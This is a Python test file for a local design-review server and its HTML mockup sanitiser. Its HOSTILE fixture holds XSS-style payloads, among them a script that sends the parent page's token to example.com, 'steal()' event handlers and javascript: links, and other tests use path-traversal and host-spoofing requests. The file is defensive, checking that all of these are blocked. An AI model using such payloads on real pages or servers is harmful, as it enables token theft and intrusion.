"""page_server.py: the server of Atelier's own page, and what it does with a project's mockups (safe_mockup.py)."""
import http.client, json, os, pathlib, re, stat, subprocess, sys, tempfile, unittest
from html.parser import HTMLParser
from urllib.parse import quote

PLUGIN = pathlib.Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PLUGIN.parent / 'orchestra' / 'scripts'))
sys.path.insert(0, str(PLUGIN / 'scripts'))
import safe_mockup  # noqa: E402

SERVER = PLUGIN / 'scripts' / 'page_server.py'
PAGE = '<html><head><meta name="token" content="__TOKEN__"><meta name="x" content="__BUILD__"></head></html>'
README = ('# Mockups for ticket 41: A screen\n\n## A: List\nFor: a long queue\nDiffers: rows\n\n'
          '## B: Cards\nFor: a short queue\nDiffers: cards\n')
HOSTILE = ('\ufeff<!-- <head> --><meta http-equiv="refresh" content="0;url=https://example.com/refresh">'
           '<!DOCTYPE html><html lang="en" data-x="<head>"><head><base href="https://example.com/base">'
           '<link rel="stylesheet" href="vendor/ink/kit.css"><link rel="preconnect" href="https://example.com">'
           '<meta http-equiv="Content-Security-Policy" content="default-src *">'
           '<script>fetch("https://example.com/?" + parent.document.querySelector("meta").content)</script>'
           '</head><body onload="steal()">'
           '<a href="https://example.com/link" target="_top">out</a><a href="/api/projects">api</a>'
           '<a href="javascript:steal()">js</a><a href="#empty">empty</a>'
           '<form action="https://example.com/form"><button formaction="https://example.com/button">go</button></form>'
           '<iframe srcdoc="x"><p>in a frame</p></iframe><object data="https://example.com/object"></object>'
           '<img src="https://example.com/img.png" srcset="https://example.com/set.png 2x">'
           '<svg><style><img src=x onerror=steal()></style><a xlink:href="https://example.com/svg">s</a>'
           '<set attributeName="href" to="https://example.com/set"/></svg>'
           '<p id="empty">Nothing yet</p></body></html>')


class Tags(HTMLParser):
    def __init__(self, text):
        super().__init__(convert_charrefs=True)
        self.found = []
        self.feed(text)
        self.close()

    def handle_starttag(self, tag, attrs):
        self.found.append((tag, dict(attrs)))


class Mockups(unittest.TestCase):
    def check(self, out):
        self.assertTrue(out.startswith(safe_mockup.HEAD), out[:200])
        self.assertIn("default-src 'none'; style-src 'unsafe-inline'; img-src data:", safe_mockup.HEAD)
        tags = Tags(out[len(safe_mockup.HEAD):]).found
        for tag, attrs in tags:
            self.assertNotIn(tag, ('script', 'base', 'link', 'iframe', 'object', 'embed', 'form', 'frame'))
            self.assertNotIn('http-equiv', attrs)
            self.assertFalse([a for a in attrs if a.startswith('on')], (tag, attrs))
            self.assertFalse(set(attrs) & {'action', 'formaction', 'target', 'srcset', 'srcdoc', 'xlink:href'}, tag)
            if tag == 'a' and 'href' in attrs:
                self.assertTrue(attrs['href'].startswith('about:srcdoc#'), attrs)
            if 'src' in attrs:
                self.assertTrue(attrs['src'].startswith('data:image/'), attrs)
        return tags

    def test_a_hostile_mockup(self):
        out = safe_mockup.safe(HOSTILE)
        tags = self.check(out)
        for gone in ('example.com', 'steal()', 'parent.document', 'javascript:', '/api/projects', 'in a frame'):
            self.assertNotIn(gone, out.replace('&lt;', '<').split('<svg>')[0], gone)
        self.assertNotIn('example.com', out)
        self.assertIn('href="about:srcdoc#empty"', out)
        self.assertIn('Nothing yet', out)
        self.assertEqual([t for t, _ in tags].count('meta'), 0)

    def test_nothing_comes_before_the_policy(self):
        for source in ('', '\ufeff<p>x</p>', '<!-- <meta> -->', '<!doctype html><p>x</p>', '<head></head>', '<!--',
                       '<p title="<head>">x</p>', '</head><meta http-equiv=refresh content=0>', 'plain words'):
            self.check(safe_mockup.safe(source))

    def test_a_style_cannot_open_a_tag(self):
        for source in ('<svg><style><script>steal()</script></style></svg>', '<style>a{content:"</style x"}',
                       '<style></style\n><p>x</p>', '<svg><style>a{}<img src=x onerror=steal()></style></svg>'):
            self.check(safe_mockup.safe(source))
        out = safe_mockup.safe('<style>@media (width < 40rem) {a::after{content:"<b>"}}</style>')
        self.assertIn('(width < 40rem)', out)
        self.assertNotIn('<b>', out)

    def test_text_and_attribute_values_stay_text(self):
        out = safe_mockup.safe('<p title="&quot;><script>x</script>">&lt;script&gt;y&lt;/script&gt;</p>')
        self.assertNotIn('<script', out)
        self.check(out)


class Base(unittest.TestCase):
    ARGS = ['--preview', '0']

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = pathlib.Path(tmp.name).resolve()
        self.hub, self.root = self.tmp / 'hub', self.tmp / 'project'
        self.write(self.root / 'docs/queue/tickets/41.md', '# A screen\n\n## Design\n\nText.\n')
        self.write(self.root / 'docs/design/41/README.md', README)
        self.write(self.root / 'docs/design/41/direction-a.html', HOSTILE)
        self.write(self.tmp / 'secret.md', '# Secret\n\n## Design\n\nsecret-words\n')
        (self.root / 'docs/design/41/direction-b.html').symlink_to(self.tmp / 'secret.md')
        self.write(self.tmp / 'dist/index.html', PAGE)
        self.write(self.tmp / 'dist/assets/app.js', 'ok()')
        self.write(self.tmp / 'dist/secret.js', 'secret()')
        self.register('proj-1', [str(self.tmp / 'gone'), 'relative', str(self.root)])

    def write(self, path, text):
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding='utf-8')

    def register(self, key, paths):
        self.write(self.hub / 'projects' / key / 'orchestra.json',
                   json.dumps({'plugin': 'orchestra', 'project': {'key': key, 'name': 'Proj', 'paths': paths}}))

    def start(self, args=None):
        env = {**os.environ, 'CLAUDE_HUB_DIR': str(self.hub), 'CLAUDE_CONFIG_DIR': str(self.tmp / 'config')}
        self.proc = subprocess.Popen([sys.executable, str(SERVER), '--page', str(self.tmp / 'dist/index.html'),
                                      *(self.ARGS if args is None else args)], env=env, text=True,
                                     stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
        self.addCleanup(self.stop)
        line = json.loads(self.proc.stdout.readline())
        self.port, self.token, self.url = line['port'], line['token'], line['url']

    def stop(self):
        if self.proc.poll() is None:
            self.proc.terminate()
        try:
            self.proc.wait(10)
        except subprocess.TimeoutExpired:
            self.proc.kill()
            self.proc.wait()
        self.proc.stdout.close()

    def ask(self, path, method='GET', token=None, host=None, body=None):
        """(status, headers, body bytes). token None: the right one; '' : none."""
        conn = http.client.HTTPConnection('127.0.0.1', self.port, timeout=10)
        try:
            conn.putrequest(method, path, skip_host=True, skip_accept_encoding=True)
            conn.putheader('Host', f'127.0.0.1:{self.port}' if host is None else host)
            if token != '':
                conn.putheader('X-Token', self.token if token is None else token)
            if body is not None:
                conn.putheader('Content-Length', str(len(body)))
            conn.endheaders(body)
            r = conn.getresponse()
            return r.status, dict(r.headers), r.read()
        finally:
            conn.close()

    def get(self, path, **kw):
        status, _, body = self.ask(path, **kw)
        return status, json.loads(body)


class Requests(Base):
    ITEM = '/api/item?project=proj-1&kind=design&id=41'

    def setUp(self):
        super().setUp()
        self.start()

    def test_wrong_or_missing_token(self):
        for path in ('/api/projects', '/api/listing?project=proj-1', self.ITEM):
            for token in ('', 'wrong'):
                self.assertEqual(self.get(path, token=token)[0], 403, path)
        self.assertEqual(self.get('/api/projects?t=wrong', token='')[0], 403)
        self.assertEqual(self.get(f'/api/projects?t={self.token}', token='')[0], 200)

    def test_wrong_host(self):
        for host in ('example.com', f'example.com:{self.port}', '127.0.0.1', f'127.0.0.1:{self.port + 1}', ''):
            for path in ('/', '/api/projects', '/assets/app.js', '/srv/hello?n=a'):
                self.assertEqual(self.ask(path, host=host)[0], 403, (host, path))
        self.assertEqual(self.ask('/api/projects', host=f'localhost:{self.port}')[0], 200)

    def test_only_get_is_answered(self):
        for method in ('HEAD', 'POST', 'PUT', 'DELETE', 'OPTIONS', 'PATCH', 'TRACE', 'BREW'):
            body = b'{}' if method in ('POST', 'PUT', 'PATCH') else None
            for path in ('/', '/api/listing?project=proj-1', '/srv/hello?n=a'):
                self.assertEqual(self.ask(path, method=method, body=body)[0], 405, (method, path))

    def test_listing_and_item(self):
        status, out = self.get('/api/listing?project=proj-1')
        self.assertEqual((status, out['picked'], out['key']), (200, True, 'proj-1'))
        self.assertEqual([r['id'] for r in out['designs']], ['41'])
        status, row = self.get(self.ITEM)
        self.assertEqual((status, row['title']), (200, 'A screen'))

    def test_no_project_picked(self):
        for path in ('/api/listing', '/api/listing?project=', '/api/item?kind=design&id=41'):
            status, out = self.get(path)
            self.assertEqual((status, out['picked']), (200, False), path)

    def test_unknown_project_and_paths_as_project(self):
        for key in ('nope', 'here', '.', '..', '../projects/proj-1', str(self.root)):
            for path in ('/api/listing?project=', '/api/item?kind=design&id=41&project='):
                self.assertEqual(self.get(path + quote(key, safe=''))[0], 404, key)

    def test_nothing_outside_the_design_files(self):
        for kind in ('design', 'flow', 'usability', 'ui-review', 'drift', 'file'):
            for ident in ('../../../secret', str(self.tmp / 'secret'), '../41', 'secret', 'README.md', ''):
                status, _, body = self.ask(f'/api/item?project=proj-1&kind={kind}&id={quote(ident, safe="")}')
                self.assertEqual(status, 404, (kind, ident))
                self.assertNotIn(b'secret-words', body)
        status, _, body = self.ask(self.ITEM)   # direction B is a link that leads out of the project
        self.assertEqual(status, 200)
        self.assertNotIn(b'secret-words', body)
        b = json.loads(body)['directions'][1]
        self.assertIsNone(b['html'])
        self.assertIn('leads out', b['error'])

    def test_a_mockup_cannot_read_the_page_or_the_token(self):
        status, headers, body = self.ask(self.ITEM)
        self.assertEqual((status, headers['Content-Type'], headers['X-Content-Type-Options']),
                         (200, 'application/json', 'nosniff'))
        shown = json.loads(body)['directions'][0]['html']
        self.assertTrue(shown.startswith(safe_mockup.HEAD))
        for gone in ('<script', 'parent.document', 'example.com', 'http-equiv="refresh"', '<base', self.token):
            self.assertNotIn(gone, shown, gone)
        for path in ('/docs/design/41/direction-a.html', '/41/direction-a.html', '/assets/direction-a.html',
                     '/api/mockup?project=proj-1&id=41'):
            self.assertEqual(self.ask(path)[0], 404, path)

    def test_page_and_its_rules(self):
        status, headers, body = self.ask('/', token='')
        self.assertEqual(status, 200)
        self.assertIn(f'content="{self.token}"', body.decode())
        self.assertNotIn('__BUILD__', body.decode())
        for rule in ("script-src 'self';", "connect-src 'self';", "frame-ancestors 'self'"):
            self.assertIn(rule, headers['Content-Security-Policy'])

    def test_assets_stay_in_their_folder(self):
        self.assertEqual(self.ask('/assets/app.js', token='')[::2], (200, b'ok()'))
        (self.tmp / 'dist/assets/link.js').symlink_to(self.tmp / 'dist/secret.js')
        for name in ('../secret.js', '..%2Fsecret.js', '%2E%2E%2Fsecret.js', '..%2Findex.html', 'link.js',
                     quote(str(self.tmp / 'dist/secret.js'), safe=''), 'none.js', ''):
            status, _, body = self.ask(f'/assets/{name}')
            self.assertEqual(status, 404, name)
            self.assertNotIn(b'secret()', body)

    def test_a_page_that_is_not_built_is_said_plainly(self):
        (self.tmp / 'dist/index.html').unlink()
        status, out = self.get('/')
        self.assertEqual(status, 404)
        self.assertIn('not built', out['error'])


class Modes(Base):  # the mode without a flag, the app on its own: test_address.py
    def test_here_is_the_given_folder(self):
        self.start(['--preview', '0', '--cwd', str(self.root)])
        self.assertEqual(self.get('/api/projects')[1]['projects'][0]['key'], 'here')
        self.assertEqual([r['id'] for r in self.get('/api/listing?project=here')[1]['designs']], ['41'])

    def test_hub(self):
        from orchestra_core import hub
        self.start(['--hub'])
        record = self.hub / 'atelier.json'
        self.assertEqual(json.loads(record.read_text()), {'port': self.port, 'token': self.token, 'pid': self.proc.pid})
        self.assertEqual(stat.S_IMODE(record.stat().st_mode), 0o600)
        self.assertEqual(hub._record(self.hub, 'atelier'), (self.port, self.token))   # the proof it checks
        self.assertNotIn(self.token, self.ask('/', token='')[2].decode())
        app = {'id': 'atelier', 'title': 'Atelier'}
        status, _, body = hub.forward(app, self.hub, 'GET', '/api/listing', 'project=proj-1&t=hubs-own', None, None)
        self.assertEqual((status, json.loads(body)['key']), (200, 'proj-1'))
        self.stop()
        self.assertFalse(record.exists())

    def test_hub_server_stops_when_idle(self):
        self.start(['--hub', '--idle', '0.5'])
        self.assertEqual(self.proc.wait(10), 0)
        self.assertFalse((self.hub / 'atelier.json').exists())

    def test_preview_writes_no_record(self):
        self.start()
        self.assertFalse((self.hub / 'atelier.json').exists())


class Persona(unittest.TestCase):
    def test_the_app_is_the_page(self):
        app = json.loads((PLUGIN / 'persona.json').read_text(encoding='utf-8'))['app']
        self.assertEqual((app['title'], app['icon'], app['dist']), ('Atelier', 'sparkle', 'app/dist'))
        self.assertEqual(app['server'], ['scripts/page_server.py', '--hub'])
        self.assertEqual(app['preview'], {'run': ['scripts/page_server.py', '--preview', '{port}'], 'port': 47828})
        self.assertEqual([(n['route'], n['label'], n['icon']) for n in app['nav']],
                         [('designs', 'Designs', 'doc'), ('flows', 'Flows', 'list'), ('drift', 'Ink drift', 'alert'),
                          ('reviews', 'Reviews', 'check')])

    def test_the_tabs_are_in_alphabetical_order(self):
        app = json.loads((PLUGIN / 'persona.json').read_text(encoding='utf-8'))['app']
        hub = [(n['route'], n['label']) for n in app['nav']]
        source = (PLUGIN / 'app/src/App.tsx').read_text(encoding='utf-8')
        block = re.search(r'^const NAV\b[^=]*=\s*\[(.*?)^\]', source, re.M | re.S).group(1)
        page = re.findall(r"\{\s*id:\s*'([^']*)',\s*label:\s*'([^']*)'", block)
        self.assertEqual(len(page), block.count('{'), 'an entry of NAV was not read')
        for nav in (hub, page):
            labels = [label for _, label in nav]
            self.assertEqual(labels, sorted(labels, key=str.casefold))
        self.assertEqual(hub, page)


if __name__ == '__main__':
    unittest.main()
